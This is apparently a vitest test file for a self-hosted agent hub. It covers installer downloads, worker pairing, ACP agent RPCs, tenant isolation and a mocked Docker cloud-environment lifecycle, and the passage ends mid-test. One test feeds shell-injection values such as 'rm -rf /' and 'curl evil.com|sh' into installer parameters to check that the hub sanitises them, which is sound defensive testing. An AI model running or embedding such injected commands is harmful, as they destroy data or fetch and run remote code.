import crypto from 'node:crypto';
import fs from 'node:fs/promises';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import type {
  DetectedAcpAgent,
  HubToWorkerMessage,
  WorkerLocalPolicySummary,
  WorkerRecord,
  WorkerToHubMessage,
} from '@cake/shared';
import { afterEach, describe, expect, it } from 'vitest';
import WebSocket from 'ws';
import { createHubServer, type HubServerInstance } from '../src/server.js';
import {
  CloudEnvManager,
  buildCloudEnvVolumeName,
  sanitizeCloudEnvSlug,
  type DockerHttpRequest,
  type DockerHttpResponse,
} from '../src/workers/cloud-env-manager.js';

function extractCookie(headers: Record<string, string | string[] | undefined>): string {
  const raw = headers['set-cookie'];
  const list = Array.isArray(raw) ? raw : raw ? [raw] : [];
  for (const item of list) {
    const match = /^cake_session=([^;]+)/.exec(item);
    if (match?.[1]) {
      return `cake_session=${match[1]}`;
    }
  }
  throw new Error('Missing cake_session cookie');
}

function makeEd25519KeyPair() {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  return {
    publicKeyPem: publicKey.export({ type: 'spki', format: 'pem' }).toString(),
    privateKeyPem: privateKey.export({ type: 'pkcs8', format: 'pem' }).toString(),
    privateKey,
  };
}

function baseLocalPolicy(
  overrides: Partial<WorkerLocalPolicySummary> = {},
): WorkerLocalPolicySummary {
  return {
    allowedRoots: ['/home/cake/workspace'],
    allowRead: true,
    allowWrite: true,
    allowShell: true,
    allowBrowser: false,
    allowDesktop: false,
    allowNetwork: true,
    allowLocalMcpBridge: false,
    allowedAcpBinaries: ['opencode', 'claude'],
    ...overrides,
  };
}

class MockWsWorker {
  readonly ws: WebSocket;
  readonly received: HubToWorkerMessage[] = [];
  readonly #waiters: Array<{
    predicate: (msg: HubToWorkerMessage) => boolean;
    resolve: (msg: HubToWorkerMessage) => void;
    reject: (err: Error) => void;
  }> = [];
  #autoHandler: ((msg: HubToWorkerMessage, w: MockWsWorker) => void) | undefined;
  closeInfo: { code: number; reason: string } | undefined;

  private constructor(ws: WebSocket) {
    this.ws = ws;
    ws.on('message', (data) => {
      const msg = JSON.parse(data.toString('utf8')) as HubToWorkerMessage;
      this.#autoHandler?.(msg, this);
      for (let i = 0; i < this.#waiters.length; i += 1) {
        const w = this.#waiters[i]!;
        if (w.predicate(msg)) {
          this.#waiters.splice(i, 1);
          w.resolve(msg);
          return;
        }
      }
      this.received.push(msg);
    });
    ws.on('close', (code, reasonBuf) => {
      this.closeInfo = { code, reason: reasonBuf.toString('utf8') };
      for (const w of this.#waiters.splice(0)) {
        w.reject(new Error(`WS closed (${code}) before expected message`));
      }
    });
  }

  static async connect(wsUrl: string): Promise<MockWsWorker> {
    const ws = new WebSocket(wsUrl);
    await new Promise<void>((resolve, reject) => {
      ws.once('open', () => resolve());
      ws.once('error', (err) => reject(err));
    });
    return new MockWsWorker(ws);
  }

  setAutoHandler(handler: (msg: HubToWorkerMessage, w: MockWsWorker) => void): void {
    this.#autoHandler = handler;
  }

  send(msg: WorkerToHubMessage): void {
    this.ws.send(JSON.stringify(msg));
  }

  waitForMessage<T extends HubToWorkerMessage['type']>(
    type: T,
    timeoutMs = 5000,
  ): Promise<Extract<HubToWorkerMessage, { type: T }>> {
    const existingIdx = this.received.findIndex((m) => m.type === type);
    if (existingIdx !== -1) {
      const [found] = this.received.splice(existingIdx, 1);
      return Promise.resolve(found as Extract<HubToWorkerMessage, { type: T }>);
    }
    if (this.closeInfo) {
      return Promise.reject(new Error(`WS already closed (${this.closeInfo.code})`));
    }
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        const idx = this.#waiters.findIndex((w) => w.resolve === wrappedResolve);
        if (idx !== -1) this.#waiters.splice(idx, 1);
        reject(new Error(`Timed out waiting for WS message '${type}'`));
      }, timeoutMs);
      const wrappedResolve = (msg: HubToWorkerMessage) => {
        clearTimeout(timer);
        resolve(msg as Extract<HubToWorkerMessage, { type: T }>);
      };
      this.#waiters.push({
        predicate: (m) => m.type === type,
        resolve: wrappedResolve,
        reject: (err) => {
          clearTimeout(timer);
          reject(err);
        },
      });
    });
  }

  async close(): Promise<void> {
    if (this.ws.readyState === WebSocket.OPEN || this.ws.readyState === WebSocket.CONNECTING) {
      this.ws.close(1000, 'test done');
      await new Promise((resolve) => setTimeout(resolve, 50));
    }
  }
}

interface MockDockerState {
  available: boolean;
  containers: Map<
    string,
    {
      id: string;
      name: string;
      payload: Record<string, unknown>;
      running: boolean;
      status: string;
    }
  >;
  volumes: Set<string>;
  networks: Set<string>;
  images: Set<string>;
  calls: DockerHttpRequest[];
}

function createMockDockerBackend(opts: { preloadedImage?: boolean } = {}): {
  state: MockDockerState;
  dockerRequest: (req: DockerHttpRequest) => Promise<DockerHttpResponse>;
} {
  const state: MockDockerState = {
    available: true,
    containers: new Map(),
    volumes: new Set(),
    networks: new Set(),
    images: new Set(
      opts.preloadedImage === false
        ? []
        : ['ghcr.io/tctcl/cake-harness/cloud-env:latest'],
    ),
    calls: [],
  };

  const dockerRequest = async (req: DockerHttpRequest): Promise<DockerHttpResponse> => {
    state.calls.push(req);
    if (!state.available) {
      throw new Error('connect ECONNREFUSED cake-socket-proxy:2375');
    }

    const url = new URL(req.path, 'http://docker.local');
    const pathname = url.pathname;

    if (req.method === 'GET' && (pathname === '/_ping' || pathname === '/version')) {
      return { statusCode: 200, body: pathname === '/_ping' ? 'OK' : '{"Version":"27.0"}' };
    }

    if (req.method === 'GET' && pathname.startsWith('/volumes/')) {
      const vol = decodeURIComponent(pathname.slice('/volumes/'.length));
      return state.volumes.has(vol)
        ? { statusCode: 200, body: JSON.stringify({ Name: vol }) }
        : { statusCode: 404, body: JSON.stringify({ message: 'no such volume' }) };
    }

    if (req.method === 'POST' && pathname === '/volumes/create') {
      const body = req.body as { Name: string };
      state.volumes.add(body.Name);
      return { statusCode: 201, body: JSON.stringify({ Name: body.Name }) };
    }

    if (req.method === 'DELETE' && pathname.startsWith('/volumes/')) {
      const vol = decodeURIComponent(pathname.slice('/volumes/'.length));
      state.volumes.delete(vol);
      return { statusCode: 204, body: '' };
    }

    if (req.method === 'GET' && pathname.startsWith('/networks/')) {
      const net = decodeURIComponent(pathname.slice('/networks/'.length));
      return state.networks.has(net)
        ? { statusCode: 200, body: JSON.stringify({ Name: net }) }
        : { statusCode: 404, body: JSON.stringify({ message: 'no such network' }) };
    }

    if (req.method === 'POST' && pathname === '/networks/create') {
      const body = req.body as { Name: string };
      state.networks.add(body.Name);
      return { statusCode: 201, body: JSON.stringify({ Id: `net_${body.Name}` }) };
    }

    if (req.method === 'POST' && pathname === '/images/create') {
      const fromImage = url.searchParams.get('fromImage') ?? '';
      state.images.add(fromImage);
      return { statusCode: 200, body: '{"status":"Pull complete"}\n' };
    }

    if (req.method === 'POST' && pathname === '/containers/create') {
      const body = req.body as Record<string, unknown>;
      const image = String(body.Image ?? '');
      if (!state.images.has(image)) {
        return {
          statusCode: 404,
          body: JSON.stringify({ message: `No such image: ${image}` }),
        };
      }
      const id = `cnt_${crypto.randomBytes(6).toString('hex')}`;
      const name = url.searchParams.get('name') ?? id;
      state.containers.set(id, {
        id,
        name,
        payload: body,
        running: false,
        status: 'created',
      });
      return { statusCode: 201, body: JSON.stringify({ Id: id, Warnings: [] }) };
    }

    const startMatch = /^\/containers\/([^/]+)\/start$/.exec(pathname);
    if (req.method === 'POST' && startMatch?.[1]) {
      const id = decodeURIComponent(startMatch[1]);
      const cnt = state.containers.get(id);
      if (!cnt) {
        return { statusCode: 404, body: JSON.stringify({ message: 'no such container' }) };
      }
      cnt.running = true;
      cnt.status = 'running';
      return { statusCode: 204, body: '' };
    }

    const stopMatch = /^\/containers\/([^/]+)\/stop$/.exec(pathname);
    if (req.method === 'POST' && stopMatch?.[1]) {
      const id = decodeURIComponent(stopMatch[1]);
      const cnt = state.containers.get(id);
      if (!cnt) {
        return { statusCode: 404, body: JSON.stringify({ message: 'no such container' }) };
      }
      cnt.running = false;
      cnt.status = 'exited';
      return { statusCode: 204, body: '' };
    }

    const jsonMatch = /^\/containers\/([^/]+)\/json$/.exec(pathname);
    if (req.method === 'GET' && jsonMatch?.[1]) {
      const id = decodeURIComponent(jsonMatch[1]);
      const cnt = state.containers.get(id);
      if (!cnt) {
        return { statusCode: 404, body: JSON.stringify({ message: 'no such container' }) };
      }
      const binds =
        ((cnt.payload.HostConfig as { Binds?: string[] } | undefined)?.Binds ?? []).map(
          (b) => ({
            Type: 'volume',
            Name: b.split(':')[0],
          }),
        );
      return {
        statusCode: 200,
        body: JSON.stringify({
          Id: cnt.id,
          State: {
            Running: cnt.running,
            Status: cnt.status,
            ExitCode: 0,
          },
          Mounts: binds,
        }),
      };
    }

    const delMatch = /^\/containers\/([^/]+)$/.exec(pathname);
    if (req.method === 'DELETE' && delMatch?.[1]) {
      const id = decodeURIComponent(delMatch[1]);
      state.containers.delete(id);
      return { statusCode: 204, body: '' };
    }

    return { statusCode: 404, body: JSON.stringify({ message: `Unhandled ${req.method} ${req.path}` }) };
  };

  return { state, dockerRequest };
}

describe('Wave B2: Self-Hosted Installers, Managed ACP RPCs, Worker Rename & Real 1-Click Cloud Envs', () => {
  const tempDirs: string[] = [];
  const servers: HubServerInstance[] = [];
  const sockets: MockWsWorker[] = [];
  const origEnv: Record<string, string | undefined> = {};

  function setEnv(key: string, val: string | undefined) {
    if (!(key in origEnv)) {
      origEnv[key] = process.env[key];
    }
    if (val === undefined) {
      delete process.env[key];
    } else {
      process.env[key] = val;
    }
  }

  async function bootHubAndUsers(opts: {
    dockerRequest?: (req: DockerHttpRequest) => Promise<DockerHttpResponse>;
    enableDocker?: boolean;
  } = {}) {
    if (opts.enableDocker !== undefined) {
      setEnv('CAKE_ENABLE_HUB_DOCKER', opts.enableDocker ? '1' : '0');
    }

    const dataDir = await fs.mkdtemp(path.join(os.tmpdir(), 'cake-waveb-'));
    tempDirs.push(dataDir);

    const hub = await createHubServer({
      sqlitePath: ':memory:',
      config: { dataDir, masterKey: 'e'.repeat(64), host: '127.0.0.1', port: 0 },
      enableMockModel: true,
      dockerRequest: opts.dockerRequest,
    });
    servers.push(hub);

    await hub.app.listen({ host: '127.0.0.1', port: 0 });
    const addr = hub.app.server.address() as AddressInfo;
    const wsUrl = `ws://127.0.0.1:${addr.port}/ws/worker`;

    const boot = await hub.app.inject({
      method: 'POST',
      url: '/api/auth/bootstrap',
      payload: { username: 'alice', password: 'alice-password-123' },
    });
    expect(boot.statusCode).toBe(201);
    const aliceCookie = extractCookie(boot.headers);
    const aliceId = boot.json().user.id as string;

    const inviteRes = await hub.app.inject({
      method: 'POST',
      url: '/api/invites',
      headers: { cookie: aliceCookie },
      payload: { canUseHubDocker: false },
    });
    expect(inviteRes.statusCode).toBe(201);
    const inviteToken = inviteRes.json().invite.token as string;

    const joinBob = await hub.app.inject({
      method: 'POST',
      url: '/api/auth/join',
      payload: {
        token: inviteToken,
        username: 'bob',
        password: 'bob-password-123',
      },
    });
    expect(joinBob.statusCode).toBe(201);
    const bobCookie = extractCookie(joinBob.headers);

    return { hub, wsUrl, aliceCookie, aliceId, bobCookie, dataDir };
  }

  afterEach(async () => {
    for (const [k, v] of Object.entries(origEnv)) {
      if (v === undefined) {
        delete process.env[k];
      } else {
        process.env[k] = v;
      }
      delete origEnv[k];
    }
    for (const s of sockets.splice(0)) {
      await s.close();
    }
    for (const srv of servers.splice(0)) {
      await srv.close();
    }
    for (const dir of tempDirs.splice(0)) {
      await fs.rm(dir, { recursive: true, force: true });
    }
  });

  it('serves /downloads/cake-worker.mjs and strictly sanitized 1-line .ps1 and .sh installers', async () => {
    const { hub, dataDir } = await bootHubAndUsers();

    // Point CAKE_WORKER_BUNDLE_PATH at a test bundle file.
    const bundlePath = path.join(dataDir, 'cake-worker-bundle.mjs');
    await fs.writeFile(bundlePath, 'console.log("cake-worker-bundle-ok");\n', 'utf8');
    setEnv('CAKE_WORKER_BUNDLE_PATH', bundlePath);

    const dlRes = await hub.app.inject({
      method: 'GET',
      url: '/downloads/cake-worker.mjs',
    });
    expect(dlRes.statusCode).toBe(200);
    expect(dlRes.headers['content-type']).toContain('application/javascript');
    expect(dlRes.body).toContain('cake-worker-bundle-ok');

    // PowerShell installer with valid query params
    const psRes = await hub.app.inject({
      method: 'GET',
      url: '/install-worker.ps1?code=123456&root=C:\\projects\\cake-v2&name=Dev-Laptop',
      headers: {
        host: 'cake.example.com',
        'x-forwarded-proto': 'https',
      },
    });
    expect(psRes.statusCode).toBe(200);
    expect(psRes.headers['content-type']).toContain('text/plain');
    expect(psRes.body).toContain('node -v');
    expect(psRes.body).toContain('https://cake.example.com/downloads/cake-worker.mjs');
    expect(psRes.body).toContain('.cake-worker');
    expect(psRes.body).toContain("'123456'");
    expect(psRes.body).toContain("'C:\\projects\\cake-v2'");
    expect(psRes.body).toContain("'Dev-Laptop'");

    // POSIX sh installer with valid query params
    const shRes = await hub.app.inject({
      method: 'GET',
      url: '/install-worker.sh?code=654321&root=/srv/app&name=prod-vps',
      headers: {
        host: 'hub.local:3100',
        'x-forwarded-proto': 'http',
      },
    });
    expect(shRes.statusCode).toBe(200);
    expect(shRes.headers['content-type']).toContain('text/plain');
    expect(shRes.body).toContain('#!/usr/bin/env sh');
    expect(shRes.body).toContain('node -v');
    expect(shRes.body).toContain('http://hub.local:3100/downloads/cake-worker.mjs');
    expect(shRes.body).toContain('$HOME/.cake-worker');
    expect(shRes.body).toContain("'654321'");
    expect(shRes.body).toContain("'/srv/app'");
    expect(shRes.body).toContain("'prod-vps'");

    // Malicious shell-injection attempts are strictly stripped/sanitized!
    const evilSh = await hub.app.inject({
      method: 'GET',
      url: `/install-worker.sh?code=${encodeURIComponent('123456;rm -rf /')}&root=${encodeURIComponent('/tmp/$(whoami)|cat`id`')}&name=${encodeURIComponent("bad';curl evil.com|sh#'")}`,
      headers: {
        host: 'evil.com;whoami',
      },
    });
    expect(evilSh.statusCode).toBe(200);
    expect(evilSh.body).not.toContain(';rm');
    expect(evilSh.body).not.toContain('$(whoami)');
    expect(evilSh.body).not.toContain('|cat');
    expect(evilSh.body).not.toContain('`id`');
    expect(evilSh.body).not.toContain('|sh');
    expect(evilSh.body).not.toContain('evil.com;whoami');
    expect(evilSh.body).toContain("PAIR_CODE='123456'");

    const evilPs = await hub.app.inject({
      method: 'GET',
      url: `/install-worker.ps1?code=notdigits&root=${encodeURIComponent('C:\\work;Invoke-Expression evil')}&name=${encodeURIComponent('pc$(calc)')}`,
    });
    expect(evilPs.statusCode).toBe(200);
    expect(evilPs.body).not.toContain(';Invoke-Expression');
    expect(evilPs.body).not.toContain('$(calc)');
    expect(evilPs.body).toContain('Read-Host');
  });

  it('serves /downloads/cake-worker.meta.json with SHA-256 and upgraded Win11 & POSIX installers', async () => {
    const { hub, dataDir } = await bootHubAndUsers();

    const bundleContent = 'console.log("cake-worker-meta-test-v1");\n';
    const bundlePath = path.join(dataDir, 'cake-worker-bundle.mjs');
    await fs.writeFile(bundlePath, bundleContent, 'utf8');
    setEnv('CAKE_WORKER_BUNDLE_PATH', bundlePath);

    const expectedSha = crypto
      .createHash('sha256')
      .update(Buffer.from(bundleContent, 'utf8'))
      .digest('hex');

    const metaRes = await hub.app.inject({
      method: 'GET',
      url: '/downloads/cake-worker.meta.json',
    });
    expect(metaRes.statusCode).toBe(200);
    expect(metaRes.headers['cache-control']).toBe('no-cache');
    const meta = metaRes.json() as {
      version: string;
      sha256: string;
      sizeBytes: number;
      updatedAt: string;
    };
    expect(meta.version.length).toBeGreaterThan(0);
    expect(meta.sha256).toBe(expectedSha);
    expect(meta.sizeBytes).toBe(Buffer.byteLength(bundleContent, 'utf8'));
    expect(Number.isNaN(Date.parse(meta.updatedAt))).toBe(false);

    // Win11 installer without code checks identity.json and supports silent update + PATH shim + SHA-256 verification
    const winRes = await hub.app.inject({
      method: 'GET',
      url: '/install-worker.ps1',
      headers: {
        host: 'cake.example.com',
        'x-forwarded-proto': 'https',
      },
    });
    expect(winRes.statusCode).toBe(200);
    expect(winRes.body).toContain('winget install OpenJS.NodeJS.LTS');
    expect(winRes.body).toContain('https://cake.example.com/downloads/cake-worker.meta.json');
    expect(winRes.body).toContain('Get-FileHash -Path $TmpWorkerPath -Algorithm SHA256');
    expect(winRes.body).toContain('cake-worker.cmd');
    expect(winRes.body).toContain("[Environment]::SetEnvironmentVariable('Path'");
    expect(winRes.body).toContain('Updated cake-worker cleanly!');
    expect(winRes.body).toContain('service install');

    // POSIX installer also verifies SHA-256 and installs ~/.local/bin/cake-worker shim
    const shRes = await hub.app.inject({
      method: 'GET',
      url: '/install-worker.sh?code=123456',
      headers: {
        host: 'cake.example.com',
        'x-forwarded-proto': 'https',
      },
    });
    expect(shRes.statusCode).toBe(200);
    expect(shRes.body).toContain('https://cake.example.com/downloads/cake-worker.meta.json');
    expect(shRes.body).toContain('SHA-256 verification failed!');
    expect(shRes.body).toContain('$HOME/.local/bin');
  });

  it('supports worker rename and Managed ACP install/login/profile RPCs with strict userId isolation', async () => {
    const { hub, wsUrl, aliceCookie, bobCookie } = await bootHubAndUsers();

    // Pair a PC worker for Alice
    const pairRes = await hub.app.inject({
      method: 'POST',
      url: '/api/workers/pair',
      headers: { cookie: aliceCookie },
    });
    expect(pairRes.statusCode).toBe(201);
    const { id: pairingId, code } = pairRes.json().pairing as { id: string; code: string };

    const workerKey = makeEd25519KeyPair();
    const ws = await MockWsWorker.connect(wsUrl);
    sockets.push(ws);

    ws.send({
      type: 'pair_hello',
      code,
      workerName: 'Old PC Name',
      kind: 'pc',
      platform: 'win32',
      rootPath: 'C:\\projects\\demo',
      publicKeyPem: workerKey.publicKeyPem,
      localPolicy: baseLocalPolicy(),
      acpAgents: [
        {
          id: 'claude',
          label: 'Claude Agent ACP',
          binaryPath: 'claude-agent-acp',
          available: false,
          clientBrokerFs: true,
          clientBrokerTerminal: false,
          clientBrokerPermission: true,
          supportsMidTurnSteer: true,
          installable: true,
          authStatus: 'unauthenticated',
          profiles: ['default'],
          activeProfile: 'default',
        },
      ],
      mcpServers: [],
    });

    await ws.waitForMessage('pair_pending');

    const confirmRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/pair/${pairingId}/confirm`,
      headers: { cookie: aliceCookie },
      payload: { confirm: true },
    });
    expect(confirmRes.statusCode).toBe(200);
    const workerId = confirmRes.json().worker.id as string;
    await ws.waitForMessage('pair_confirmed');

    // 1. Worker rename + tenant isolation
    const bobRename = await hub.app.inject({
      method: 'PATCH',
      url: `/api/workers/${workerId}`,
      headers: { cookie: bobCookie },
      payload: { name: 'Hijacked' },
    });
    expect(bobRename.statusCode).toBe(404);

    const aliceRename = await hub.app.inject({
      method: 'PATCH',
      url: `/api/workers/${workerId}`,
      headers: { cookie: aliceCookie },
      payload: { name: 'Workstation Pro' },
    });
    expect(aliceRename.statusCode).toBe(200);
    expect(aliceRename.json().worker.name).toBe('Workstation Pro');

    // Wire mock worker RPC handler for acp_install, acp_login, acp_profile_set
    const refreshedAfterInstall: DetectedAcpAgent[] = [
      {
        id: 'claude',
        label: 'Claude Agent ACP',
        binaryPath: '/usr/local/bin/claude-agent-acp',
        available: true,
        clientBrokerFs: true,
        clientBrokerTerminal: false,
        clientBrokerPermission: true,
        supportsMidTurnSteer: true,
        installable: true,
        authStatus: 'unauthenticated',
        profiles: ['default'],
        activeProfile: 'default',
      },
    ];

    const refreshedAfterLogin: DetectedAcpAgent[] = [
      {
        ...refreshedAfterInstall[0]!,
        authStatus: 'authenticated',
        profiles: ['default', 'work'],
        activeProfile: 'work',
      },
    ];

    ws.setAutoHandler((msg, w) => {
      if (msg.type === 'acp_install') {
        w.send({
          type: 'acp_install_result',
          requestId: msg.requestId,
          result: {
            ok: true,
            agentId: msg.agentId,
            installedPath: '/usr/local/bin/claude-agent-acp',
            output: 'Installed claude-agent-acp',
          },
          acpAgents: refreshedAfterInstall,
        });
      } else if (msg.type === 'acp_login') {
        w.send({
          type: 'acp_login_result',
          requestId: msg.requestId,
          result: {
            ok: true,
            agentId: msg.agentId,
            profile: msg.profile ?? 'default',
            status: 'awaiting_browser',
            authUrl: 'https://claude.ai/oauth/device?code=ABCD-1234',
            deviceCode: 'ABCD-1234',
          },
          acpAgents: refreshedAfterLogin,
        });
      } else if (msg.type === 'acp_profile_set') {
        if (msg.profile === 'bad-profile') {
          w.send({
            type: 'acp_profile_result',
            requestId: msg.requestId,
            ok: false,
            error: 'Unknown profile bad-profile',
          });
          return;
        }
        w.send({
          type: 'acp_profile_result',
          requestId: msg.requestId,
          ok: true,
          acpAgents: [
            {
              ...refreshedAfterLogin[0]!,
              profiles: ['default', 'work', msg.profile],
              activeProfile: msg.profile,
            },
          ],
        });
      }
    });

    // 2. Bob cannot invoke ACP RPCs on Alice's worker
    const bobInstall = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/acp/install`,
      headers: { cookie: bobCookie },
      payload: { agentId: 'claude' },
    });
    expect(bobInstall.statusCode).toBe(404);

    // 3. Alice installs ACP agent -> updates stored worker.acpAgents
    const installRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/acp/install`,
      headers: { cookie: aliceCookie },
      payload: { agentId: 'claude' },
    });
    expect(installRes.statusCode).toBe(200);
    expect(installRes.json().result.ok).toBe(true);
    expect(installRes.json().result.installedPath).toBe('/usr/local/bin/claude-agent-acp');
    expect(installRes.json().acpAgents[0].available).toBe(true);

    // 4. Alice triggers ACP login
    const loginRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/acp/login`,
      headers: { cookie: aliceCookie },
      payload: { agentId: 'claude', profile: 'work' },
    });
    expect(loginRes.statusCode).toBe(200);
    expect(loginRes.json().result).toMatchObject({
      ok: true,
      agentId: 'claude',
      profile: 'work',
      status: 'awaiting_browser',
      deviceCode: 'ABCD-1234',
    });

    // 5. Alice switches/creates ACP profile -> updates stored worker.acpAgents
    const profileRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/acp/profile`,
      headers: { cookie: aliceCookie },
      payload: { agentId: 'claude', profile: 'personal', create: true },
    });
    expect(profileRes.statusCode).toBe(200);
    expect(profileRes.json().ok).toBe(true);
    expect(profileRes.json().acpAgents[0].activeProfile).toBe('personal');

    const workersAfter = await hub.app.inject({
      method: 'GET',
      url: '/api/workers',
      headers: { cookie: aliceCookie },
    });
    const storedWorker = (workersAfter.json().workers as WorkerRecord[]).find(
      (w) => w.id === workerId,
    );
    expect(storedWorker?.name).toBe('Workstation Pro');
    expect(storedWorker?.acpAgents[0]?.activeProfile).toBe('personal');

    // Error propagation from acp_profile_set
    const badProfileRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/acp/profile`,
      headers: { cookie: aliceCookie },
      payload: { agentId: 'claude', profile: 'bad-profile' },
    });
    expect(badProfileRes.statusCode).toBe(400);
    expect(badProfileRes.json().code).toBe('WORKER_RPC_ERROR');
  });

  it('CloudEnvManager unit lifecycle: probe, pull-on-404, create, inspect, stop, start, remove+volume', async () => {
    const { state, dockerRequest } = createMockDockerBackend({ preloadedImage: false });
    const manager = new CloudEnvManager({
      dockerRequest,
      image: 'ghcr.io/tctcl/cake-harness/cloud-env:latest',
      network: 'cake-cloud-envs',
      hubInternalUrl: 'http://app:3100',
    });

    expect(sanitizeCloudEnvSlug('My Sandbox #1!')).toBe('my-sandbox-1');
    expect(buildCloudEnvVolumeName('usr_1234567890', 'My Sandbox!')).toBe(
      'cake_cloudenv_usr12345_my-sandbox',
    );

    expect(await manager.probeAvailable()).toBe(true);

    const created = await manager.createCloudEnv({
      userId: 'usr_abcdef123456',
      name: 'Cloud Dev!',
      pairCode: '998877',
      preinstallAcp: ['opencode', 'gemini'],
    });

    expect(created.volumeName).toBe('cake_cloudenv_usrabcde_cloud-dev');
    expect(created.state).toBe('running');
    expect(state.volumes.has(created.volumeName)).toBe(true);
    expect(state.networks.has('cake-cloud-envs')).toBe(true);
    expect(state.images.has('ghcr.io/tctcl/cake-harness/cloud-env:latest')).toBe(true);

    const container = state.containers.get(created.containerId);
    expect(container).toBeDefined();
    expect(container?.payload.Labels).toEqual({
      'cake.managed': 'true',
      'cake.userId': 'usr_abcdef123456',
      'cake.envName': 'Cloud Dev!',
    });
    expect(container?.payload.HostConfig).toMatchObject({
      Memory: 2 * 1024 * 1024 * 1024,
      NanoCpus: 2_000_000_000,
      RestartPolicy: { Name: 'unless-stopped' },
      Binds: [`${created.volumeName}:/home/cake`],
      NetworkMode: 'cake-cloud-envs',
    });
    expect(container?.payload.Env).toEqual([
      'CAKE_HUB_URL=http://app:3100',
      'CAKE_PAIR_CODE=998877',
      'CAKE_WORKER_NAME=Cloud Dev!',
      'CAKE_WORKER_KIND=docker',
      'CAKE_WORKER_ROOT=/home/cake/workspace',
      'CAKE_PREINSTALL_ACP=opencode,gemini',
    ]);

    expect(await manager.inspectState(created.containerId)).toBe('running');
    await manager.stopContainer(created.containerId);
    expect(await manager.inspectState(created.containerId)).toBe('stopped');
    await manager.startContainer(created.containerId);
    expect(await manager.inspectState(created.containerId)).toBe('running');

    await manager.removeContainer(created.containerId, true);
    expect(await manager.inspectState(created.containerId)).toBeNull();
    expect(state.volumes.has(created.volumeName)).toBe(false);

    state.available = false;
    expect(await manager.probeAvailable()).toBe(false);
  });

  it('spawns 1-Click Cloud Envs via Docker Engine API, auto-confirms pairing, and enforces start/stop/delete isolation', async () => {
    const { state, dockerRequest } = createMockDockerBackend();
    const { hub, wsUrl, aliceCookie, bobCookie } = await bootHubAndUsers({
      dockerRequest,
      enableDocker: true,
    });

    // 1. Docker status reflects enabled + dockerAvailable + image + activeCount
    const statusRes = await hub.app.inject({
      method: 'GET',
      url: '/api/workers/docker/status',
      headers: { cookie: aliceCookie },
    });
    expect(statusRes.statusCode).toBe(200);
    expect(statusRes.json()).toEqual({
      enabled: true,
      dockerAvailable: true,
      canUseHubDocker: true,
      image: 'ghcr.io/tctcl/cake-harness/cloud-env:latest',
      activeCount: 0,
    });

    // Non-docker user gets 403
    const bobSpawn = await hub.app.inject({
      method: 'POST',
      url: '/api/workers/docker',
      headers: { cookie: bobCookie },
      payload: { name: 'Bob Cloud' },
    });
    expect(bobSpawn.statusCode).toBe(403);

    // 2. Alice spawns a 1-Click Cloud Env
    const spawnRes = await hub.app.inject({
      method: 'POST',
      url: '/api/workers/docker',
      headers: { cookie: aliceCookie },
      payload: { name: 'Cloud Box', preinstallAcp: ['opencode'] },
    });
    expect(spawnRes.statusCode).toBe(201);
    const spawnBody = spawnRes.json() as {
      containerId: string;
      name: string;
      pairingId: string;
      state: string;
    };
    expect(spawnBody.name).toBe('Cloud Box');
    expect(spawnBody.state).toBe('creating');
    expect(state.containers.has(spawnBody.containerId)).toBe(true);

    // Extract the pairing code passed to the container Env
    const spawnedCnt = state.containers.get(spawnBody.containerId)!;
    const envVars = spawnedCnt.payload.Env as string[];
    const pairCodeEnv = envVars.find((e) => e.startsWith('CAKE_PAIR_CODE='));
    const pairCode = pairCodeEnv!.slice('CAKE_PAIR_CODE='.length);
    expect(pairCode).toMatch(/^\d{6}$/);

    // 3. Simulated cloud-env container connects and sends pair_hello -> auto-confirmed!
    const cloudKey = makeEd25519KeyPair();
    const cloudWs = await MockWsWorker.connect(wsUrl);
    sockets.push(cloudWs);

    cloudWs.send({
      type: 'pair_hello',
      code: pairCode,
      workerName: 'Cloud Box',
      kind: 'docker',
      platform: 'linux',
      rootPath: '/home/cake/workspace',
      publicKeyPem: cloudKey.publicKeyPem,
      localPolicy: baseLocalPolicy(),
      acpAgents: [],
      mcpServers: [],
    });

    const pendingMsg = await cloudWs.waitForMessage('pair_pending');
    const confirmedMsg = await cloudWs.waitForMessage('pair_confirmed');
    expect(confirmedMsg.workerId).toBe(pendingMsg.workerId);
    const workerId = confirmedMsg.workerId;

    // Verify stored worker has dockerContainerId and dockerContainerState='running'
    const workersRes = await hub.app.inject({
      method: 'GET',
      url: '/api/workers',
      headers: { cookie: aliceCookie },
    });
    const worker = (workersRes.json().workers as WorkerRecord[]).find(
      (w) => w.id === workerId,
    );
    expect(worker).toBeDefined();
    expect(worker?.kind).toBe('docker');
    expect(worker?.dockerContainerId).toBe(spawnBody.containerId);
    expect(worker?.dockerContainerState).toBe('running');

    // Status activeCount is now 1
    const statusAfter = await hub.app.inject({
      method: 'GET',
      url: '/api/workers/docker/status',
      headers: { cookie: aliceCookie },
    });
    expect(statusAfter.json().activeCount).toBe(1);

    // 4. Bob cannot stop/start/delete Alice's cloud env
    const bobStop = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/docker/stop`,
      headers: { cookie: bobCookie },
    });
    expect(bobStop.statusCode).toBe(403);

    // 5. Alice stops, restarts, and deletes the cloud env (+ volume)
    const stopRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/docker/stop`,
      headers: { cookie: aliceCookie },
    });
    expect(stopRes.statusCode).toBe(200);
    expect(stopRes.json().state).toBe('stopped');
    expect(state.containers.get(spawnBody.containerId)?.running).toBe(false);

    const startRes = await hub.app.inject({
      method: 'POST',
      url: `/api/workers/${workerId}/docker/start`,
      headers: { cookie: aliceCookie },
    });
    expect(startRes.statusCode).toBe(200);
    expect(startRes.json().state).toBe('running');
    expect(state.containers.get(spawnBody.containerId)?.running).toBe(true);

    const delRes = await hub.app.inject({
      method: 'DELETE',
      url: `/api/workers/${workerId}/docker?deleteVolume=1`,
      headers: { cookie: aliceCookie },
    });
    expect(delRes.statusCode).toBe(200);
    expect(delRes.json().deletedVolume).toBe(true);
    expect(state.containers.has(spawnBody.containerId)).toBe(false);

    // Worker is revoked after container deletion
    const workersAfterDel = await hub.app.inject({
      method: 'GET',
      url: '/api/workers',
